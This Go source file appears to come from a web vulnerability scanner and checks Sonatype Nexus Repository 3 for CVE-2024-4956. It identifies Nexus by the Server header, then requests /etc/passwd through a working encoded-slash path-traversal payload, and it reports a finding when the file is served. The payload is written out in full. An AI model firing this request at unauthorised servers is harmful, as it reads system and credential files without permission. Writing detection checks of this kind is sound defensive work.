package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(NexusTraversal{}) }

const ruleNexusTraversal = "app.nexus.cve-2024-4956"

// nexusRead climbs from Nexus's root resources with %2F, which Jetty
// decodes after Nexus has checked the path.
var nexusRead = "/" + strings.Repeat("%2F", 7) + strings.Repeat("..%2F", 7) + "etc%2Fpasswd"

// NexusTraversal checks Sonatype Nexus Repository 3 for CVE-2024-4956
// (before 3.68.1): a path of encoded slashes and dot segments reaches any
// file the server can read, without credentials: its admin password file,
// its database, its keys. Exploited widely (CISA KEV).
//
// On Nexus (its Server header names it and its version; where that
// doesn't rule it out), it requests /etc/passwd through that path, sent as
// written: a passwd line is the finding. Reads only. Validated on 3.68.0
// and 3.69.0 in test/labs/nexus.
type NexusTraversal struct{}

func (NexusTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.nexus-traversal",
		Name: "Sonatype Nexus Repository path traversal (CVE-2024-4956)",
		Description: "On Nexus Repository 3, requests /etc/passwd through encoded slashes and dot segments: the file " +
			"means any file can be read without credentials. Reads only.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "nexus_repository", Versions: []string{"3.0.0 - 3.68.0"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "nexus", "java", "traversal", "disclosure"},
		Rules:         []string{ruleNexusTraversal},
	}
}

func (NexusTraversal) Run(ctx context.Context, env *engine.Env) error {
	nexus := false
	for _, ex := range pages(env) {
		if strings.HasPrefix(ex.Response.Header.Get("Server"), "Nexus/") {
			nexus = true
			break
		}
	}
	if !nexus {
		return nil
	}
	req, err := rawRequest(ctx, env, http.MethodGet, nexusRead, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = nexusRead
	ev.Highlight = string(m)
	ev.Data = map[string]string{"shown": "/etc/passwd was served through encoded slashes and dot segments, without credentials"}
	env.Emit(finding.Finding{RuleID: ruleNexusTraversal, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: (&url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: "/"}).String(),
			Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
		Evidence: ev})
	return nil
}
